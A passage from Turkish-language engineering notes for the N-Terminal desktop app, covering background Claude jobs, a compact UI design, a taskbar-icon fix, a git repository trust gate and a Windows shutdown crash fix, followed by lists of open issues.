  `silenced`). Durdurulamayan iş hepsi kapalıyken de söyleniyor, ama pencerenin içinde.
- İşin sekmesi güncellemeden sonra aynı session'la geri açılıyor (`reopenJob`). Çalışan işe
  bağlanan Claude süreç kaydı yazmıyor: session komuttan biliniyor, "konuşması yok" yanıtı
  onun için sayılmıyor. Sayılsaydı sekme boş bir Claude ile açılırdı.
- Sıra, arayüz sekmelerini bildirene kadar iş başlatmıyor (`Inner::tabs_known`, en çok 15
  saniye). Güncellemeden sonra session'ının kapanmasını bekleyen iş, sekme daha geri
  açılmadan o session'a girerdi. Bildirim açılıştan yarım saniye kadar sonra geliyor.
- Kapalı ağ sunucusundaki klasör sırayı 42 saniye kilitlerdi: projenin kökü sıra
  kilitliyken aranıyor. Session listesinin denetimi kullanılıyor (`agents::share_closed`).

**Agora** ([ersinkoc/Agora](https://github.com/ersinkoc/Agora)) kullanıcının isteğiyle
incelendi. Terminale yazıp durumu kancalardan ve ekrandan okuyor, ajanları bir akış diliyle
bağlıyor; `--bg` kullanmıyor. Oradaki uyarılardan çıkanlar: kesilen iş sürdürülürken önce
duruma baktırmak, önceki sonucu çit içinde vermek, saat geri alınınca donmamak, Claude'un
kendi bildirimini kullanıcı iletisi saymamak. Akış dili, roller ve ajanlar arası ileti
alınmadı.

**Doğrulama.** Dayanılan davranışlar: `node scripts/claude-bg-deneme.mjs`, yaklaşık bir
dakika, token harcamıyor. **Claude Code güncellenince onu koşun**, hangisinin değiştiğini
söylüyor. Kurallar: `jobs_tests.rs`, `claude_bg_tests.rs`, `job_runner_tests.rs`,
`jobsPage.test.tsx`, `useJobs.test.ts`, `jobs.test.ts`. Gerçek pencerede (Windows 11,
geliştirme derlemesi, gerçek Claude Code, sahte API): kurulumdan sonuca bütün durumlar,
yanıtlama, sekmede izin, işin sekmesinde `/clear` yazıp durdurmak ve sürdürmek, Claude'un iş
sırasında açtığı worktree'nin kalması, uygulama ölünce süren iş (tam başlarken ölünce de),
yazılamayan ve daha yeni sürümden kalan `jobs.json`, dar pencere, açık ve koyu tema, üç
tasarım, zil ve sessiz grup, güncelleme gibi kapatılıp açılınca işe bağlı sekme.

### 1.48 Sıkı: dördüncü tasarım

**İstek:** "yeni bir tasarım üzerinde çalışır, compact ve profesyonel olması önemli …
Tüm ekranları düşünerek tasarlamalarını yap." Çizimler görüldükten sonra: "Bunu yeni
tasarım olarak ekleyelim. Adını da sen belirle.", "Kişi isterse görünümde bu tasarımı
seçebilir olsun".

Ana ekran için üç yön çizildi: bugünküne yakın ray ve liste, tek ağaç, üst şerit. Tek
ağaç seçildi: terminal büyüyor ve başka gruptaki sekmenin durumu da görünüyor. Adı
**Sıkı** (İngilizce Compact, ayarda `compact`). Varsayılan Kokpit kaldı. Bu değeri
tanımayan eski bir sürüm Kokpit'e düşüyor.

**Kazancı.** ÖLÇÜLDÜ: 1440×900, arayüz ve terminal yazısı 14 px, Kokpit'e göre. Terminal
gerçek pencerede, listeler sahte veriyle.

| Kaydırmadan görünen | Kokpit | Sıkı |
|---|---|---|
| Terminal, sütun × satır | 138×28 | 145×32 |
| Terminal, sunucu çalışırken | 138×26 | 145×32 |
| Terminal, 760×460 pencerede | 53×10 | 60×14 |
| Sekme, Sessions açık / kapalı | 5 / 9 | 18 / 32 |
| Port / değişen dosya / dosya ağacı | 20 / 22 / 23 | 28 / 27 / 33 |
| Geçmiş / favori | 14 / 10 | 28 / 28 |
| Komut paleti / dosya paleti | 15 / 12 | 23 / 21 |
| Tüm sessionlar | 35 | 32 |

Yalnız Tüm sessionlar üç satır kaybediyor: satırı öteki listelerle aynı, 24 px.

**Yerleşim.**

- Sekme şeridi, bağlam çubuğu ve sunucu adresi şeridi yok. Yer başlık çubuğunda, gerisi
  tek durum satırında. Komut satırı boşta da çalışırken de aynı yükseklikte: sunucu
  başlayınca terminal küçülmüyor, kabuk ekranı yeniden çizmiyor.
- Ayarlar ve Tüm sessionlar Portlar gibi tam sayfa, terminalin üstünde açılıyor. Oturum ve
  Geçmiş bölümleri Genel'in içinde; o bölümleri açan yerler oraya gidiyor.
- Geçmiş ve favoride satır yalnız komutu taşıyor. Klasör, süre, not ve düğmeler seçilenin
  ayrıntısında, panelin dibinde. O çubuk seçim yokken de yerinde: seçince açılırken dipteki
  satıra çift tıklamanın ikinci tıkı "Çalıştır"a düşüyor, komut sormadan koşuyordu.
- Yan panel terminalin yanında; pencere 72 rem'den darsa üstünde. O zaman durum satırı, açık
  dosya ve terminalde arama kutusu panelin solunda kalan yere sığıyor.
- Kenar çubuğu kapatılınca grupların baş harfleriyle 44 px'lik şerit kalıyor, işaretler
  orada da duruyor.
- Proje eklenmemişken ilk açılış kutusu: klasör ekle, yedekten geri yükle, tema.

**Nasıl kuruldu.**

- `useCompact()`i yalnız öğelerinin YERİ değişen bileşenler soruyor, renk ve ölçü
  `compact.css`te. İki yerleşimin ortak parçaları ayrı dosyada (`railParts`, `statusParts`,
  `tabLists`, `usePanels`, `useRailDrag`): davranışın ikinci kopyası yok.
- Pencere eşikleri `@container app | list` ve em. `@media` kullanıcının yazı boyunu
  bilmiyor. İçinden menü açılan öğe (`.main`, `.statusbar`) container DEĞİL: eski WebKit
  (macOS 15'e kadar) içindeki `position: fixed` menüleri ona göre yerleştiriyor. Durum
  satırının darlığını o yüzden `CompactStatus` ölçüyor.
- `.app:has(…)` yok. Tarayıcı onu kökteki `data-design`dan önce soruyor, yani seçili olmayan
  tasarımın kuralı da işliyor. ÖLÇÜLDÜ: Kokpit'te 62 harf yazarken stil hesabı 126 ms, kural
  sınıfa çevrilince 26. Kokpit böylece eski sürümle eşit: yazarken 212 / 204 ms, sekme
  değiştirirken 144 / 144 ms (yeni / eski, iki örnek yan yana). Bekçisi `premium.test.ts`.
- Yüzeyler ve yazı tonları `themes.ts` `compactColors`ta, yazının geldiği her zeminde 4,5
  karşıtlıkla. CSS'te sabit yüzdeyle karıştırılınca Solarized Açık'ta soluk yazı 3,64'e,
  One Half Dark'ta seçili satırdaki kırmızı 3,46'ya düşüyordu. Kökte satır içi stil olan
  değişkeni CSS ezemiyor: `--text-dim` ve benzerleri `body`de yeniden tanımlanıyor.
- İşaretler biçimle de ayrılıyor: ● çalışıyor, ◆ sizi bekliyor, ✓ bitti ve bakılmadı,
  × hata verdi, ○ daha açılmadı. Başarıyla biten komutun şeridi gri.

**Doğrulama.** Öteki üç tasarımda ekranlar eski kodla öğe öğe karşılaştırıldı (koyu ve açık
tema, iki dil, üç pencere boyu, bölme görünümü): tasarım seçici (dördüncü kart, dördü yan
yana sığsın diye daralan kartlar, Klasik'in açıklamasındaki bir sözcük) dışında fark yok.
Sıkı beş temada, iki dilde, 11, 14 ve 20 px yazıyla, 760×460'a kadar çizilip taşma ve
karşıtlık için ölçüldü. Gerçek pencerede (Windows 11, üretim hâli, ayrı veri klasörü):
Ayarlar'dan geçiş (kabuk aynı süreç), sunucu başlatıp Portlar'dan durdurmak, commit, stash,
dal seçici, fark, geçmiş, dosya arama ve görüntüleme, sekmeyi sürükleyip başka gruba
taşımak, ad değiştirmek, bölme, en küçük pencere, kapatıp açınca aynen gelmesi. Komut
bloğunun başındaki klasör adının altının kesildiği ancak orada görüldü: sahte veride o satır
yok. Testler: `compact.test.tsx`, `compactPanels.test.tsx`, `settingsPage.test.tsx`, renkler
`surfaceContrast.test.ts`.

### 1.49 Elle güncellemeden sonra görev çubuğunda boş simge

**Bildirilen (0.4.35):** "son sürümü kurdum taskbarda iconu görünmüyor", ardından: "bu
sorun diğer kullanıcılarda olursa çözemeyebilir. Bunu doğrudan çözecek bir şey
yapamıyor muyuz". Program da kısayollar da doğru simgeyi gösteriyordu; düğmede boş bir
sayfa vardı, uygulamayı yeniden açmak düzeltmiyordu.

**Kök neden, iki parça.**

- Görev çubuğu simgeyi Başlat menüsü kısayolundan, o da exe'den alıyor ve gezgin sonucu
  önbellekte tutuyor. Exe yokken simgeler tazelenirse boş sayfa önbelleğe giriyor, exe
  geri gelince de oradan okunuyor.
- Tauri'nin `setup.exe`'si eski sürümü bulunca "Uninstall before installing" seçili bir
  sayfa gösteriyor. Kaldırıcı exe'yi, kısayolları ve görev çubuğu sabitlemesini siliyor;
  kurucu sabitlemeyi geri koyamıyor. Uygulamanın içinden güncellemede bu yok, orada
  kurucu zaten üstüne yazıyor.

ÖLÇÜLDÜ (Windows 11 26200; düğmenin resmi `PrintWindow` ile, deneme programları kendi
kimliğiyle): exe yokken `SHCNE_ASSOCCHANGED` gönderilince boş sayfa kalıcı oluyor. Exe'yi,
klasörünü ya da kısayolu bildirmek, kısayola dokunmak, düğmeyi silip yeniden eklemek onu
düzeltmiyor. `SHCNE_ASSOCCHANGED` düzeltiyor ama var olan düğmede değil, sonra
açılanda. Kullanıcının kurulumunda önbelleği o anda kimin tazelettiği görülmedi: aynı
kurucuyla sabitlemesiz denemelerde simge hiç boşalmadı, programdan sabitlemeyi ise Windows
sessizce yok sayıyor.

**Çözüm.**

- `taskbar_icon.rs`: kurulum değiştiyse (exe ile `uninstall.exe`nin boyu ve tarihi, kayıt
  `taskbar-icon.txt`te) ilk açılışta, pencere kurulmadan önce tek `SHCNE_ASSOCCHANGED`.
  0,15 sn sürüyor; gezgin yanıt vermezse en çok 2 sn beklenip açılışa devam ediliyor. Her
  açılışta gönderilmiyor: masaüstündeki bütün simgeleri tazeletiyor.
- `src-tauri/nsis/installer.nsi`: kurulu sürüm daha eskiyse o sayfa da klasör sayfası da
  atlanıyor, yenisi aynı klasöre üstüne yazılıyor. Aynı sürüm (onar / kaldır), eski sürüme
  dönüş ve MSI'dan geçiş Tauri'deki gibi. Şablon MSI'daki gibi üretiliyor
  (`scripts/nsis-template.mjs`).

Denenip bırakılan: pencerenin kendi simgesini bildirmesi (`RelaunchIconResource`,
`WM_SETICON`). Başlat menüsünde kısayol varken Windows ikisini de yok sayıyor.

**Doğrulama.** Gerçek uygulama, kalıcı boş simge üç kez üretilip üstüne açıldı: üçünde de
logo geldi. Kurulum değişmemişken (bildirim yok) boş kaldı, `uninstall.exe` değişince
düzeldi. Şablonla derlenen deneme kurucusu on durumda koşuldu: program açıkken elle
güncelleme, aynı sürüm, eskiye dönüş, `/P /UPDATE`, `/S` iki yönde, ilk kurulum, başka
klasördeki kurulum. Sabitlenmiş düğmeyle denenemedi. Testler: `taskbar_icon_tests.rs`,
`tauriConfig.test.ts`.

### 1.50 Git: depo güven kapısı

**İstenen:** "güvenlik testleri yapan bir session oluştur", bulunanlar için de "hepsini
düzeltsin, bunları düzeltme bizi engelliyor mu kullanım konusunda".

**Kök neden.** Dal rozeti bir klasöre girince kendiliğinden `git status` koşturuyor,
deponun kendi ayarı da git'e program çalıştırabiliyor. Git'in sahiplik denetimi burada
korumuyor: arşivden çıkan klasörün sahibi kullanıcının kendisi.

**Çözüm.**

- `git_trust.rs`: git başlamadan önce deponun ayarı, depo açılmadan okunuyor. Yalnızca
  bilinen zararsız anahtarlar varsa git koşuyor, yoksa "Git duraklatıldı · İncele". Liste
  yasaklıların değil izinlilerin: git'in ileride ekleyeceği anahtar da soruya düşüyor.
  Karar `trusted-repos.json`da; bir deponun bütün çalışma ağaçları tek kayıt.
- `git::locate`: kapının baktığı depo ile git'in açacağı depo aynı olmak zorunda, arama bu
  yüzden git'in kuralını izliyor. Hangisinin açılacağı belirsizse git hiç başlatılmıyor.
- Git dizini ya da nesneleri başka bir ağ klasöründe olan depoda, kullanıcı güvenene kadar
  o adrese dokunulmuyor: Windows'ta adresin varlığına bakmak bile oturum özetini karşı
  sunucuya gönderiyor.
- Windows'ta indirilmiş arşivden çıkan depo bir kez soruluyor. ÖLÇÜLDÜ: gezgin çıkardığı
  her dosyaya `Zone.Identifier` koyuyor, `git clone` ve `git init` hiç koymuyor.
- Koruma bayrakları yalnızca göstermek için koşan git'te (`git_guarded`). Commit, gönderme
  ve stash terminaldeki gibi (`git_at`). ÖLÇÜLDÜ: bayraklar ortamdan kancalara geçiyor,
  çıplak depoya bakan bir `pre-commit` onlar yüzünden düşüyordu.
- Dal seçici dal adını kabuğa göre tırnaklıyor; tırnakla da güvenli olmayan adı
  göndermiyor, söylüyor (`checkoutCommand`).
- Geri alma yalnızca o dosyaya dokunuyor. Adında köşeli parantez olan dosyayı geri almak
  benzer adlı dosyayı da geri alıyordu (`--literal-pathspecs`).
- Yedekleme, ortam değişkenlerinin dosyaya düz metin yazıldığını söylüyor.
- CI'da güncelleme imza anahtarı yalnızca `main` ve `v*` etiketinde ortama giriyor.
  Duyurulmuş açığı olan paketler yükseltildi.

Denenip bırakılan: ayar dosyasını değişme zamanına göre önbelleğe almak. Zamanı korunarak
değiştirilen dosyada eski karar kalıyordu, içerik karşılaştırılıyor.

**Ekranda iki tuzak.** `pollGit` güven değişimini göremiyor (`HEAD` ve `index` aynı):
"Çıkar"dan sonra rozet eski hâlinde kalıyordu, `recheckGit` açık bütün klasörleri yeniden
okuyor. `direction: rtl` ile `unicode-bidi: plaintext` Chromium 159'da yolu baştan değil
sondan kırpıyor; baştan kırpan `.path-tail` ve içinde `<bdi dir="ltr">`.

**Kullanıma etkisi, ölçüldü.** Geliştirme makinesindeki 58 deponun hiçbirinde soru
çıkmadı. Kancalı commit ve gönderme, ağ klasöründeki depo, ek çalışma ağacı, çıplak depo
düzeni, reftable, sha256, kısmi klon ve stash 0.4.36 ile aynı sonucu veriyor. Rozetin ilk
okuması 122–145 ms'den 174–179 ms'ye çıktı, sonrakiler aynı (19 depo, ortanca). Kendi
süzgeci olan depoda (git-crypt, nbstripout) bir kez soruluyor.

**Doğrulama.** Gerçek uygulama, üretim hâli, dört tasarım: rozet, pencere, güvenme,
çıkarma, aynı deponun iki sekmesi, indirilmiş depo. Testler: `git_trust_tests.rs`,
`git_tests.rs`, `TrustGate.test.tsx`, `SecurityPanel.test.tsx`, `refreshGit.test.ts`,
`branches.test.ts`, `mcpTools.test.ts`.

CI makinesinde uygulamanın veri klasörü yok; ona bağlı bir hata yerelde görünmüyor. Ayarı
okuyan git'e "olmayan" yol olarak o klasörün altı veriliyordu, klasörün kendisi de
olmayınca git hiç başlamıyor ve her depo duraklıyordu. Aynı koşulu yerelde kurmak için
testleri olmayan bir `NTERMINAL_DATA_DIR` ile koşun.

## 2. Açık işler

Sıra önerisi yukarıdan aşağı.

### 2.1 Sekme geçişinde hayalet yazı — ÇÖZÜLDÜ

**Belirti.** Sağ panel (Geçmiş / Favoriler / Değişiklikler) açılıp kapanınca
terminalin son satırlarında eski blok başlıkları — dizin rozeti (`.block-cwd`)
ve süre rozeti (`.block-badge`) — yanlış satıra çizili kalıp statik çıktının
(örn. `ls`) üstüne biniyordu.

**Neden xterm değil.** Büyütünce üst üste binen şeyin yuvarlak dizin rozeti ve
`41 ms` gibi süre rozeti olduğu görüldü: bunlar xterm'in çizdiği metin değil,
`TerminalBlocks` DOM katmanı. Yani hata xterm boyama artığı değil, uygulamanın
kendi katmanının ESKİ konumda kalması. Ayırt edici soru da bunu doğruladı:
kaydırınca (yani bir `onScroll` gelince) düzeliyordu — veri değil, katmanın son
çizimi eskiydi.

**Kök neden.** Katman kendini xterm'in `onRender`ına bağlı tazeliyor. Panel
aç-kapa net boyut değişimini sıfıra indirdiğinde [`safeFit`](src/terminal/TerminalSession.ts)
satır/sütun aynı kaldığı için erken dönüyor: `fit` yok, `onRender` yok, katmanı
yeniden çizen kimse yok. Ama genişlik değişti ve geometri önbelleği düştü, yani
katman eski geometriyle ekranda kalıyor; ekran statikse düzeltecek sonraki çizim
de gelmiyor. Deterministik değildi çünkü `ResizeObserver`ın olayları
birleştirmesine ve net boyut değişimine bağlıydı — hızlı aç-kapa ile deterministik
üretildi.

**Çözüm.** Kap her boyutlandığında blok katmanı KOŞULSUZ tazeleniyor:
`ResizeObserver` geri çağrısı `onContainerResize`e alındı ve sonunda
`notifyBlocks()` çağrılıyor (`setDisplay`in görünür olurken zaten yaptığı iş).
Ucuz ve tekrarlanabilir. Test: `src/terminal/resizeBlocks.test.ts` — `attach`
jsdom'da xterm canvas bağlamına takıldığı için `ResizeObserver` geri çağrısı
doğrudan test edilemiyordu; bu yüzden yol `onContainerResize` yöntemine ayrıldı
ve test fitin ETKİSİZ olduğu (hatanın çıktığı) durumu kuruyor.

### 2.2 Üçüncü skill: arayüz metni / i18n

`.claude/skills/` altında iki skill var: `calistir` (uygulamayı çalıştırma ve
gözle doğrulama) ve `testler` (doğrulama zinciri). Üçüncüsü yazılmadı:
arayüz metni kuralları — her metnin `messages.ts` içinde İKİ dille tanımlanması,
cümle stili, `data-setting` ile `settingsIndex` eşleşmesi, kullanılmayan anahtar
denetimi. Bu oturumda bu testlere en çok takılan yer burasıydı, yani skill'in
karşılığı var.

### 2.3 Küçük açık uçlar

- Favori grubu **yeniden adlandırma**: bugün her favorinin alanını tek tek
  düzenlemek gerekiyor. Grup adı serbest metin olduğu için toplu yeniden
  adlandırma ayrı bir işlem ister.
- Geri alma **birden çok dosya** için yok (yalnızca satır bazında).
- `Build FE` sekmesinin dizini yanlış (`...WebAPI`); bu bir veri kalıntısı,
  sekmede bir kez `cd` yapmak yeterli.

### 2.4 Değişiklikler paneli: commit ve push'un açık uçları

§1.17'nin bilinçli olarak dışarıda bıraktıkları ve elle denenmemiş yerleri:

- **Pull yok.** Uzak ilerideyse push reddedilir; panel bunu düğmeye basmadan
  önce söylüyor ama çözümü (`git pull`) terminale bırakıyor. Panele pull
  eklenirse birleştirme/çakışma durumu da paneli ilgilendirir; ayrı bir iş.
- **Push için zaman aşımı yok.** Ağ takılırsa düğme "Gönderiliyor…"da kalır (Rust
  tarafındaki süreç bitene kadar). Tüm yazma işleri tek kuyrukta olduğu için o
  süre boyunca sonraki ekle/çıkar/commit işlemleri de bekler.
- **Dosya bazında sahneleme; satır ya da blok bazında yok.** Kısmen eklenmiş bir
  dosya (`MM`) kutuda "ara" görünüyor ama bölmek için terminal gerekiyor.
- **Uzak tanımlı olmasa da "Yayınla" görünüyor.** Tıklamak "uzak depo tanımlı
  değil" hatası veriyor. Uzağı bilmek her durum okumasına bir `git` süreci daha
  eklerdi (bkz. `git.rs` baş yorumu: süreç bedava değil).
- **Yayınlanmamış dalda kaç commit ileride olduğu bilinmiyor** (yalnızca "yayınla"
  yazıyor): yukarı akış yokken `ahead` hesaplanamıyor.
- **Gerçek Tauri penceresinde uçtan uca elle denenmedi.** Rust gerçek git'le, arayüz
  sahte IPC'li harness'te sınandı; ikisini bağlayan IPC sözleşmesini
  `lib/ipcContract.test.ts` denetliyor. Windows/CI'da Rust testleri de
  koşulmadı (yalnızca macOS).
- **YANLIŞ HATA: `git add` izlenen ama yok sayılan klasördeki dosyada `1` dönüyor.**
  Gerçek örnek (yatas): `.gitignore` `js-storefront/yatas/.vscode`u yok sayıyor, içindeki
  dosyalar ise izleniyor. `git add -- <izlenen dosya>` dosyayı EKLİYOR ama "The following
  paths are ignored by one of your .gitignore files: …" yazıp çıkış kodu **1** veriyor
  (scratch depoda üretildi). `stage` çıkış koduna bakıyor: toplu kutu "Dosya seçimi
  değiştirilemedi" gösteriyor, oysa iş görülmüş. Önerilen düzeltme
  ([`git.rs`](src-tauri/src/git.rs) `stage`): izlenenler için `add -u -- <yollar>` (yok sayma
  denetimi yok), izlenmeyenler için `ls-files --others --exclude-standard -z -- <yollar>`
  ile dosyaları bulup tek tek `add`. **`-f` kullanma:** dizin yolunda (porcelain
  `?? dizin/` veriyor) yok sayılan dosyaları da ekler. Rust'a dokunacağı için
  (`tauri dev` uygulamayı yeniden başlatır) kullanıcıya sorulmadan yapılmadı.

### 2.5 Stash'in açık uçları

§1.19'un bilinçli olarak dışarıda bıraktıkları:

- **Kapalı satırlarda `+N -M` sayacı yok.** Sayaç farkla birlikte çiziliyor ve fark
  yalnızca açık satır için isteniyor. Tek bir `git diff HEAD --numstat -z
  --no-renames` bütün sayaçları verir (yeniden adlandırmada `--no-renames` şart:
  satırın farkı yalnızca yeni yolu alıyor, yani tüm dosya "eklendi" görünüyor ve
  sayaç onunla tutmalı); takipsiz dosyalar için satır sayısı ayrıca okunmalı.
- **Stash'ten dal oluşturma yok** (IntelliJ'deki "Create Branch"), **`--keep-index`
  yok**, **hepsini temizle (`stash clear`) yok**.
- **Sayaç reflog dosyasına dayanıyor.** `reftable` arka ucunda (`git init
  --ref-format=reftable`, git ≥ 2.45) `logs/refs/stash` yok: sayı hep 0 görünür ve
  terminalden atılan `git stash` kendiliğinden görünmez. Bölüm başlığı yine durur
  ve liste `git stash list`ten okunur; kendi işlemlerimiz durumu zaten tazeliyor.
- **Dosya listesi 200'de kesiliyor** ("… ve N dosya daha"); tümünü görmek için
  terminal gerekiyor.
- **Zaman aşımı yok.** Takılan bir `git` süreci "atılıyor…"da kalır; tüm yazma
  işleri tek kuyrukta olduğu için sonrakiler de bekler (push için de aynı, §2.4).
- **Gerçek Tauri penceresinde elle denenmedi; Windows'ta Rust testleri koşulmadı.**
  Rust gerçek git'le, arayüz sahte IPC'li harness'te sınandı. (30 Eylül:
  yanıt kutusuyla birleştirmeden sonra Windows'ta koşuldu — 264 + 13, stash
  testleri dahil geçti.)

### 2.6 Windows Installer'ın kapatma isteğinde çökme — ÇÖZÜLDÜ

**Gözlenen (30 Eylül, Windows olay günlüğü).** MSI kurulurken Restart Manager
açık N-Terminal'e (09:23'ten beri çalışan, pid 16988) kapanmasını söyledi;
süreç iki saniye sonra `0xc0000409` ile düştü (Application Error 1000, ardından
WER `BEX64`). Düzgün kapanışın işleri (çalışma alanı, ekran çıktıları)
yapılmadı. Aynı yol Windows güncellemesinden sonra yeniden başlatmada ve oturum
kapatmada da işliyor.

**Yakalandı** (kurulu uygulamaya dokunmadan, yalıtılmış örnekte). Geliştirme
yapısına Restart Manager'ın GUI uygulamaya gönderdiği iletiler
(`WM_QUERYENDSESSION`, ardından `WM_ENDSESSION` + `ENDSESSION_CLOSEAPP`):

```
panicked at …\tao-0.35.3\src\platform_impl\windows\event_loop\runner.rs:371:25:
cannot move state from Destroyed
```

Düzeltmesiz sürüm yapısına gerçek `RmShutdown`: aynı panik, `RmShutdown` 2018
ms, Application Error 1000 `0xc0000409`, WER `BEX64` (P9 = 7,
`FAST_FAIL_FATAL_APP_EXIT`, yani Rust'ın abort'u). Olay günlüğündeki imzanın
aynısı.

**Kök neden tao'da.** tao `WM_ENDSESSION`ı kendi gizli ileti penceresinde
(`Tao Thread Event Target`) karşılıyor: olay döngüsünü `Destroyed` yapıyor ve
`0` dönüyor. Oturum kapanırken Windows süreci ardından kendisi sonlandırıyor;
Restart Manager ise sonlandırmıyor, uygulamanın kendisinin çıkmasını bekliyor.
İleti döngüsü dönmeye devam ediyor ve gelen ilk Tauri iletisi (IPC yanıtı, PTY
çıktısı) `Destroyed`dan çıkmaya çalışıp panikliyor. Sürüm profilinde
`panic = "abort"`: panik doğrudan `0xc0000409`.

**Çözüm** ([`session_end.rs`](src-tauri/src/session_end.rs)). tao'nun
penceresine tao'dan sonra bir alt sınıf takılıyor; comctl32 son takılanı önce
çağırdığı için `WM_ENDSESSION(TRUE)` tao'ya hiç ulaşmıyor. Yerine düzgün
kapanış:

1. `WM_QUERYENDSESSION`: arayüze `app:session-end` gidiyor ve `flushAllState`
   (kapatma düğmesinin kaydının aynısı) başlıyor. Yanıt yine "evet".
2. `WM_ENDSESSION(TRUE)`: kaydın bitmesi bekleniyor, en fazla 3 sn. Kayıt
   komutları ana iş parçacığında koştuğu için bekleme iletileri kendisi işliyor.
3. `kill_all`, `cleanup_before_exit` (tepsi simgesi kalkıyor), çıkış.

"Arka planda kal" burada geçerli değil: kapatan sistem.

Kararlar:

- **Kayıt soru aşamasında başlıyor.** Oturum kapanırken WebView2 süreçleri de
  `WM_ENDSESSION` alıyor ve bizden önce kapanabilir; soru aşamasında herkes
  ayakta. İptal edilen bir kapanışın (`WM_ENDSESSION(FALSE)`) bedeli fazladan
  bir kayıt.
- **Süreç `WM_ENDSESSION`ın içinde bitiyor** (tao 0.37'nin yaptığı da bu).
  Dönüp Tauri'nin çıkışını beklemek, oturum kapanırken Windows'un süreci o arada
  kesmesine açık kalırdı.
- **tao güncellenmedi.** 0.37.0 aynı iletide süreci hemen bitiriyor ve Tauri
  2.12 istiyor: çökme giderdi ama son kayıt yine yapılmazdı, olay işleyicisi
  çalışırken gelen `WM_ENDSESSION` da orada hâlâ panik
  ([tao#1345](https://github.com/tauri-apps/tao/issues/1345)). Alt sınıf
  tao'nun sürümünden bağımsız önce çalışıyor; Tauri güncellendiğinde de kalmalı.

**Ölçüldü** (yalıtılmış örnek, kurulu uygulama açıkken):

| | Düzeltmeden önce | Sonra |
|---|---|---|
| Sürüm yapısı, gerçek `RmShutdown` | `0xc0000409`, 2018 ms | rc=0, 46–87 ms |
| Arayüz kaydı | yapılmadı | 5–14 ms; `workspace.json` ve ekran çıktısı istekle aynı anda |

Pencere gizliyken ("arka planda kal") sonuç aynı; kabuk, conhost ve WebView2
süreçlerinin hepsi kapandı, arkada süreç kalmadı.

Tepsi simgesi süreç içinden ölçüldü (yalnızca karalama kopyasında): tepsinin
penceresi `cleanup_before_exit`te yok ediliyor ve tray-icon'un `Drop`u ondan
önce `NIM_DELETE` yapıyor, hata yazmadı. Dışarıdan ölçmek işe yaramadı:
`Shell_NotifyIconGetRect` zorla sonlandırılmış, kesin hayalet bırakan süreçte de
"yok" diyor, UI Automation da taşma panelini kapalıyken görmüyor. Bu yüzden
eski yapıdaki hayalet simge yeniden ölçülemedi; kodda tao çökmeden önce
Tauri'nin çıkış temizliğini de çalıştırıyor, 0.2.1'de simge o yolda da kalkıyor
olabilir.

**Testler.** [`session_end_tests.rs`](src-tauri/src/session_end_tests.rs)
gerçek tao döngüsüyle koşuyor (`tauri_runtime_wry::tao`, Tauri'nin kullandığı
sürüm; Windows'a özel sınama bağımlılığı). İstek başka iş parçacığından,
Restart Manager gibi yanıt beklenerek gidiyor (soru → iptal → son), ardından
bir kullanıcı olayı. Yakalama kaldırılınca iki test üretimdeki iletiyle, aynı
satırda düşüyor (denendi). Diğer ikisi beklemenin süre sınırını tutuyor: yanıt
vermeyen sayfa ve hiç boşalmayan kuyruk. [`lib/sessionEnd.test.ts`](src/lib/sessionEnd.test.ts):
olay adı iki tarafta aynı, onay kayıttan sonra gidiyor (sıra ters çevrilince
düşüyor, denendi), kayıt düşse de onay gidiyor.

**Elle tekrar:** [`calistir/oturum-sonu.ps1`](.claude/skills/calistir/oturum-sonu.ps1),
kullanımı `calistir` skill'inde. Geliştirme yapısı konsol alt sistemli ve
Restart Manager onu `Console` sayıp ileti göndermiyor; orada `-Mode ileti`.
Gerçek `RmShutdown` (`-Mode api`) için sürüm yapısı gerekiyor.

### 2.7 Fark penceresinin açık uçları

§1.23'ün bilinçli olarak dışarıda bıraktıkları, IntelliJ'den farklar:

- **Birleşik görünümde ve daraltılmış parça varken yazılamıyor** (IntelliJ'de
  yazılıyor): yazı alanının satırları bölmeninkilerle örtüşmüyor. Kalem önce
  yan yana / açık görünüme geçiyor.
- **Ana pencere kapanırken** fark penceresi Rust'tan yok ediliyor
  (`CloseRequested` yok): son 400 ms içinde yazılıp kaydedilmemiş olan gidiyor.
- **UTF-8 olmayan dosya** (kayıplı çözülmüş) ancak kayıtta anlaşılıyor
  (`not-text` bandı); yazmaya izin vermeden önce sezilmiyor.
- **Geri alma geçmişi dosya başına ve geçişte siliniyor**; IntelliJ belge
  başına tutuyor.
- Yazma Windows'ta (WebView2) denenmedi; hizalama Chromium'da ölçüldü.
- ~~Fark penceresinde sözdizimi renklendirmesi yok~~ — ÇÖZÜLDÜ (§1.30). Kalan
  bir risk, ÖLÇÜLMEDİ: satırlar sanal çiziliyor (görünen + 12 satır pay); çok
  hızlı kaydırmada pay aşılırsa kenar bir kare boş kalabilir. Salt okunur
  bölmelerde hep böyleydi; renkli düzenlemede yazı alanının harfleri saydam
  olduğu için artık orada da geçerli.
- **"Align Changes in Side-by-Side Diff" yok** (dişli menüsünde): karşılıklı
  satırları boş dolguyla hizalayan kip. Satır modeli (`buildRows`) dolgu
  satırını taşıyabilecek biçimde, eklenmesi orada.
- **Stash farkları pencerede açılmıyor**; yalnızca çalışma ağacı değişiklikleri.
- **Pencere boyu hatırlanmıyor** (ana pencerenin %90'ı); IntelliJ boyutu saklıyor.
- **Ana pencere kapanınca fark pencerelerinin kapanması gerçek uygulamada
  denenmedi** (kod yolu `on_window_event`, yalnızca kaynak kuralı testli).
  Windows'ta (WebView2) pencere hiç denenmedi; macOS'ta denendi.

### 2.8 Dosya paneli ve içerik aramasının açık uçları

Bkz. §1.25.

- **Görüntüleyicide dosya içi arama yok.** "Terminalde ara" kısayolu açık dosya
  varken paneli kapatıp terminalde arıyor; dosyanın içinde ⌘F/Ctrl+F ile
  aramak ayrı bir iş (eşleşme işareti hazır: `.viewer-mark`).
- **İki arama iki ayrı dosya kümesine bakıyor.** Ad araması (`files::list`)
  `.gitignore`ı okumuyor, içerik araması (depoda) okuyor: `.env` adla
  bulunuyor, içinde aranmıyor. Ad aramasını da `git ls-files`e bağlamak
  tutarlı olurdu; Ctrl+P'nin bilinen davranışını değiştirdiği için yapılmadı.
  "Yok sayılanları da ara" seçeneği de yok.
- **Değiştir (replace) yok**; yalnızca arama.
- **Sağ panel açıkken görüntüleyici dar** (terminalin genişliği). Katmanı sağ
  panelin üstüne de taşımak düşünüldü; panel dört satıra yayıldığı için
  yarısı örtülüp yarısı görünürdü.
- **Gerçek uygulamada denenmedi**: tarayıcı düzeneğinde ve ekran dışı
  WKWebView'de doğrulandı. Windows'ta (WebView2) ve Ctrl+Shift+G hiç
  denenmedi.
- Görüntüleyici dosyanın ilk 512 KB'ını gösteriyor, arama 2 MB'a kadar
